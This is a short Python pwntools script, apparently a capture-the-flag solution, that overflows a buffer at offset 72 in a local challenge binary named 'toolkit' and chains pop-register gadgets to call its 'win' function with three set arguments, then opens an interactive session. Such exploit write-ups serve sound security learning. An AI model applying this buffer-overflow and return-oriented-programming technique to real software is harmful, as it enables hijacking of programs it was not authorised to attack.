#!/usr/bin/env python3 
from pwn import *
context.binary=elf=ELF("./toolkit",checksec=False)

p = process(elf.path)
offset_rip = 72

a = 0x1111111111111111
b = 0x2222222222222222
c = 0x3333333333333333

p.recvuntil(b"[toolkit] Input: ")

payload = flat(
    b"A" * offset_rip,
    p64(elf.sym.ret_gadget),
    p64(elf.sym.pop_rdi_ret),p64(a),
    p64(elf.sym.pop_rsi_ret),p64(b),
    p64(elf.sym.pop_rdx_ret),p64(c),
    p64(elf.sym.win)
)
p.send(payload)
p.interactive()